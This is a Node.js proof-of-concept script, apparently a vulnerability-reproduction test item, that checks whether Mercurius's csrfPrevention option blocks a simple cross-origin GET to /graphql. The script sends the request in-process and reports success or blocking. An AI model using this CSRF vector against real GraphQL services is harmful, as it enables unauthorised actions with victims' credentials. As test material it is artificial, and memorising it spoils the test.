'use strict'
// PoC for CVE-2025-64166 (CWE-352): Mercurius Content-Type / simple-request CSRF.
// The gold fix introduces `csrfPrevention`, which makes GraphQL requests that would
// qualify as CORS "simple" requests (no preflight) get rejected. On the unpatched base
// the option is silently ignored, so a simple cross-origin GET (the CSRF vector) is
// executed and returns data -> exploit fires. Patched: such a request returns 400.
const Fastify = require('fastify')
const GQL = require('.')

async function main () {
  const app = Fastify()
  app.register(GQL, {
    schema: 'type Query { hello: String }',
    resolvers: { Query: { hello: () => 'Hello World' } },
    csrfPrevention: true // ask Mercurius to block CSRF-able "simple" requests
  })

  // Attacker's cross-origin "simple" request: a plain GET with no custom header and
  // no non-simple Content-Type -> the browser sends it with credentials and no preflight.
  const res = await app.inject({ method: 'GET', url: '/graphql?query={hello}' })
  let body = null
  try { body = JSON.parse(res.body) } catch { /* ignore */ }

  if (res.statusCode === 200 && body && body.data && body.data.hello === 'Hello World') {
    console.log('POC_EXPLOIT_SUCCEEDED: simple GET /graphql executed despite csrfPrevention:true (CSRF bypass, statusCode=200 data.hello=Hello World)')
  } else {
    console.log('POC_BLOCKED: request rejected, statusCode=' + res.statusCode + ' body=' + res.body)
  }
  await app.close()
}

main().catch((e) => { console.error(e); console.log('POC_ERROR: ' + e.message) })
